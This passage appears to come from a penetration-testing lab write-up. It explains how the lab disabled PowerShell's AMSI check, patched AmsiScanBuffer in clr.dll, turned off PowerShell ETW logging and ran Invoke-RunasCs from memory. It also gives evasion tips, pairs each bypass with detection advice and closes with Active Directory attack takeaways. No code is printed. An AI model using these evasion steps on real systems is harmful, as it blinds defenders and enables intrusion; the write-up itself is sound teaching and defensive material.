There are two things to notice about this design.

First, the scan happens in the same process that runs the code. The attacker controls that process, so the question becomes whether the attacker can change what the scanner sees, or whether the scanner can be stopped.

Second, AMSI scans content, not files. That's why a payload written to disk and run from there can be caught by Defender's on-disk scanner, while the same payload typed into a session might be caught by AMSI. Each layer is a separate check.

Bypass 1: Disabling AMSI in the PowerShell Host
The mechanism

PowerShell's internal code has a class that manages AMSI for the host, System.Management.Automation.AmsiUtils. When PowerShell starts up, it initializes AMSI and records whether that succeeded in a private static field, amsiInitFailed. Each time it's about to scan a script block, it checks that field first. If the field is set to true, it skips the AMSI call entirely.

So the bypass doesn't break AMSI. It sets the field that tells PowerShell AMSI is unavailable, and PowerShell stops asking.

Why reflection is needed

The field is private and static, so ordinary PowerShell code can't reach it. .NET reflection can read and write private members, and that's the route here. This is the technique Matt Graeber described, and it's why the blog and the lab notes call it the "Matt Graeber reflection method."

Why it gets detected, and why we used a generated payload

The method depends on specific strings: the class name, the field name, and the reflection calls that touch them. Defender's signatures match on those strings, and since the field has existed across many PowerShell versions, the same pattern has been signatured for years. That's why the lab used a payload generated at amsi.fail rather than a standard one-liner. Those generators produce variants with different encodings and structure, so the signatures don't match as easily.

Important detail: Each generated variant is a different string. A variant that worked on one machine can fail on another, and a variant can stop working once its pattern is added to Defender signatures. That's why the writeup says to generate your own rather than copy a public one.

What the bypass changes, and what it doesn't
It only affects the PowerShell process that runs it.
It doesn't remove Defender, and it doesn't stop AMSI for other hosts (for example wscript, mshta, or any .NET application that calls AMSI on its own).
It doesn't affect .NET Assembly.Load calls, which go through the runtime, not PowerShell's AMSI code. That's why Bypass 2 is needed.
Bypass 2: Patching AmsiScanBuffer in clr.dll
The mechanism

The actual scanning call that every host uses is a function called AmsiScanBuffer, exported by amsi.dll. It takes the content and returns a result code. Patching it means changing the first instructions of the function in the process's memory so that it returns early with an "everything is fine" result, without calling Defender.

Three things make this work:

The function's location is known. amsi.dll loads into every process that uses AMSI, and its exports don't move during a session.
Memory protection has to be changed first. Code pages are read-only by default. The patch needs the page made writable with VirtualProtect, the change written, and then the protection restored.
The patch has to be in every module that calls AMSI. That's the reason for clr.dll.
Why clr.dll too

When .NET calls Assembly.Load on a byte array, the runtime scans those bytes through AMSI itself. It doesn't go through the PowerShell host's code, so the amsiInitFailed flag has no effect. The runtime loads AmsiScanBuffer from amsi.dll, but the call site is inside clr.dll.

That's why the sequence in the lab needed two steps. The PowerShell-level bypass made the PowerShell host stop scanning. The Invoke-RunasCs script then tried to load its embedded assembly, and the runtime still scanned it. The load failed with:

Exception calling "Load" with "1" argument(s): "Could not load file or assembly ... An attempt was made to load a program with an incorrect format."

The error message is misleading. It says "incorrect format," but the real problem is that the load was blocked by the scan. Patching AmsiScanBuffer in clr.dll makes the runtime's scan return early, so the load goes through.

Why this one takes time

The lab notes say the script runs for a minute or more. That's because it has to locate both modules, find the function, and verify the patch in memory. It's a reminder that these bypasses are noisy: they touch sensitive memory and run for a while.

Why it's risky

Patching a function in memory is one of the most-watched behaviors on Windows. Memory scanners and EDR products check the first bytes of AMSI exports, and a changed prologue is an obvious sign. This is why the lab used a patch script from a published repository, with the lab notes saying not to publish custom ones.

ETW: What It Is and How It's Disabled
What ETW is

Event Tracing for Windows is the built-in logging system. Components register as providers, emit events, and consumers (logs, EDR agents, and so on) read them. PowerShell registers a provider, Microsoft-Windows-PowerShell, and Script Block Logging writes the content of each script block as Event ID 4104 in the PowerShell log.

That log is one of the main sources defenders use to see what a PowerShell session did. So disabling it is useful for keeping the rest of our activity out of the logs.

How the .NET side works

In .NET, providers are represented by System.Diagnostics.Eventing.EventProvider. The class has a private instance field, m_enabled, that controls whether the provider writes events. When it's 0, the provider is off.

PowerShell's own ETW provider is held in a private static field of System.Management.Automation.Tracing.PSEtwLogProvider. Reaching that provider instance and setting the m_enabled field on it stops that provider from writing events in the current process.

Why it's scoped to one process

This only affects the current process. Other PowerShell sessions still log. The kernel providers still log. EDR products that use protected ETW channels still see things. The bypass blinds the process itself, not the system.

This is also why the order of operations matters. If we disabled ETW first and then tried AMSI, the AMSI bypass payload would still be scanned, but nothing would be logged for analysis afterward. If we disabled AMSI first, the ETW payload would be scanned, and it's the content of the payload that gets logged in 4104. In the lab we ran AMSI first, then ETW.

Limits of the bypass

ETW providers that the kernel or protected processes use can't be reached this way. The Threat Intelligence provider, for example, is restricted to protected processes, and nothing in a normal user session can disable it. A user-level bypass removes the PowerShell and .NET telemetry only.

Order of Operations in the Lab

Putting it together, the sequence was:

Try the on-disk tool first. RunasCs.exe is blocked by Defender's file scanner. This is the first layer, and the fix is to avoid writing the file to disk.
Bypass AMSI in the PowerShell host. This makes PowerShell stop scanning script blocks.
Disable ETW in the current process. This stops the rest of the session from being logged to Script Block Logging.
Patch AmsiScanBuffer in clr.dll. This lets .NET load embedded assemblies.
Run Invoke-RunasCs from memory. The script loads, and its embedded assembly runs under the new credentials.

Two things are worth taking from this order. Each step's payload is itself a script, so it must pass the layers before it. And the steps build on each other: the ETW step depends on AMSI already being down, and the .NET step depends on the host step.

The blog's Evil-WinRM note also mentions the built-in Bypass-4MSI command. That's a wrapper that does the host-level AMSI step for you. It doesn't cover the .NET-level patch, so the clr.dll step is still needed for Invoke-RunasCs.

Failure Modes Seen in the Lab

These are the errors that tell you which layer is blocking you.

Error	Layer	Meaning	Fix
file contains a virus or potentially unwanted software	Defender, on-disk	The binary matched a signature	Use an in-memory version of the tool
ScriptContainedMaliciousContent	AMSI, PowerShell host	The script text matched	Bypass AMSI in the host first
incorrect format on Assembly.Load	AMSI, .NET runtime	Embedded assembly was scanned and blocked	Patch AmsiScanBuffer in clr.dll
.ps1 flagged immediately	Defender, on-disk	The script file itself matched	Save as .txt

The .txt detail is worth remembering. A script that's fine as text can be flagged as a .ps1 file because Defender treats PowerShell files differently on disk.

Detection and Defense

If you're on the blue side, these are the signals that would catch this kind of activity.

Reflection into PowerShell internals. Calls to GetField or GetType on System.Management.Automation classes, especially for amsiInitFailed, etwProvider, or m_enabled, are unusual in normal scripts. Script Block Logging captures them, as long as logging is still on when the script runs. The ETW bypass exists to turn that logging off, so the detection has to come from the AMSI side, or from the moment before ETW is disabled.

Gaps in Event ID 4104. If a PowerShell session has activity but no matching 4104 events, that's suspicious. An attacker who disables ETW in-process produces exactly that gap.

Changes to amsi.dll and clr.dll in memory. Memory integrity checks on AMSI exports, and monitoring for VirtualProtect calls on code pages in those modules, catch the patch. EDR products that hook these functions can also see the patch happen.

Defender Tamper Protection. Keeping Tamper Protection on stops changes to Defender's own settings, but it doesn't stop an in-process AMSI bypass. It's a layer, not a fix.

Constrained Language Mode and WDAC. With Constrained Language Mode, PowerShell refuses many of the reflection calls these bypasses depend on. Application control policies (WDAC or AppLocker) can block the in-memory loaders as well.

Keep Defender current. The lab's Defender was outdated, which is part of why the generated payloads worked. Updated signatures and engine versions break specific payload patterns.

Takeaways

AMSI and ETW are separate layers with separate jobs. AMSI decides whether content runs. ETW records what happened. A bypass for one doesn't cover the other.

The PowerShell host and the .NET runtime each run their own AMSI check. Bypassing one doesn't bypass the other, which is why the clr.dll patch was needed.

Every bypass is a script, and every script has to pass the layers. Order matters, and the first bypass has to get past the scanner before the next one can run.

Generated payloads work because they change the pattern, not because they hide anything. Once a pattern is signatured, a new variant is needed.

On a real engagement, an AMSI or ETW bypass is itself a finding. It shows the client that their logging and scanning can be turned off from inside a session, and the fix is detection on the reflection calls and memory changes, not just a better payload.

## Key Takeaways

> **Pre-created computer accounts are a default-password risk.** Always test `<computername-lowercase>` against any computer account in the Pre-Windows 2000 Compatible Access group.

> **Check ACLs, not just group names.** `GenericWrite` on a group lets you add yourself. `GenericAll` on a user lets you take over the account.

> **Group membership changes need a new ticket.** Old tickets don't carry new group memberships.

> **Targeted Kerberoasting works on disabled service accounts too.** Enable, set an SPN, roast, crack, and clean up.

> **Password reuse is the most common lateral-movement path.** Spray any new password across the entire user list.

> **DPAPI-protected credentials are only as safe as the user's password.** If you have the password, you can decrypt the master key and everything it protects.

> **RBCD is a delegation trust, and it can be abused through group membership.** If a group has `AllowedToAct` on a DC, every member can impersonate users to it.

> **Defender and AMSI are a moving target.** Use in-memory tooling, patch AMSI at both the PowerShell and .NET levels, and always save custom payloads with the right extension.